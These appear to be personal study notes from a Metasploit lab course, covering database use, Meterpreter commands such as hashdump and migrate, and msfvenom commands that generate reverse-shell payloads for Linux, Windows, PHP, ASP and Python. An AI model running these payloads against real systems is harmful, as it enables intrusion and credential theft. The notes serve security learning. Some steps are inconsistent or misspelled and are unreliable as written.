#web #enum

# Information

Metasploit has a database function to simplify project management and avoic possible parameter value confusions. To avoic this, you can type **sudo systemctl start postgresql && msfdb init** 
The main modules (such as scannars, fuzzers etc.) can be found in the /opt/metasploit-framework/embedded/framework/modules directory, we can see it via the **tree** command:
![[Pasted image 20230910211127.png]]

We can also use workspaces with the command **wokspace -a tryhackme** 
If you run Nmap using the command **db_nmap**, the results will be saved to the database, which we can check with the **hosts** and **services** commands. Once the information stored, you can get the rhosts back by the flag -R (rhosts -R). With the -S parameter, we can search after services: 
![[Pasted image 20230911023254.png]]
Some definitions that might be helpful in the future when running an exploitation:
- **Adapters:** An adapter wraps single payloads to convert them into different formats. For example, a normal single payload can be wrapped inside a Powershell adapter, which will make a single powershell command that will execute the payload.  

- **Singles:** Self-contained payloads (add user, launch notepad.exe, etc.) that do not need to download an additional component to run.
- **Stagers:** Responsible for setting up a connection channel between Metasploit and the target system. Useful when working with staged payloads. “Staged payloads” will first upload a stager on the target system then download the rest of the payload (stage). This provides some advantages as the initial size of the payload will be relatively small compared to the full payload sent at once.
- **Stages:** Downloaded by the stager. This will allow you to use larger sized payloads

# Vulnerability Scanning

Besides the msfconsole, we can look after automatic enumeration scripts and scanning modules as well, we can use the **search** command for that. The scanner modules are inside the auxiliary modules. We can use the **info** command to get more details about the module.

# Meterpreter

We can get the session PID(process id) via the command `getpid`, and get the other processes by `ps`. With the command `migrate <process id>`.  The basic method of get the user is the `getuid` command and the hashdump gets the hashes. We can use the `search` command with the flag `-f <filename>`. The `shell` command opens a shell. We can also get the information with the command `sysinfo` or for any other help, as always, we can use `?` or `help`.

# Exploitation

We can use the command **show payloads** to get them, then use them by the command `set payload <payload number>`
Once a session is opened, you can background it using CTRL+Z or abort it via CTRL+C. We can get it back with the command `sessions -i <session number>` 

# Msfvenom

We can also generate payloads via the command `msfvenom`
and list the payloads with the `-l payloads` or get the formats with `--list formats` 
An example command of payload generating is:
`msfvenom -p php/meterpreter/reverse_tcp LHOST=10.10.186.44 -f raw -e php/base64
Then we can start the listener in msfconsole by the command `use exploit/multi/handler` and set the payload to `php/reverse_php`
then we can set the listener port and host, and run the nc.

Other payloads:
Linux Executable and Linkable Format (elf)

`msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f elf > rev_shell.elf
The .elf format is comparable to the .exe format in Windows. These are executable files for Linux. However, you may still need to make sure they have executable permissions on the target machine. For example, once you have the shell.elf file on your target machine, use the chmod +x shell.elf command to accord executable permissions. Once done, you can run this file by typing ./shell.elf on the target machine command line.

Windows
`msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f exe > rev_shell.exe

PHP
`msfvenom -p php/meterpreter_reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f raw > rev_shell.php

ASP
`msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f asp > rev_shell.asp

Python
`msfvenom -p cmd/unix/reverse_python LHOST=10.10.X.X LPORT=XXXX -f raw > rev_shell.py

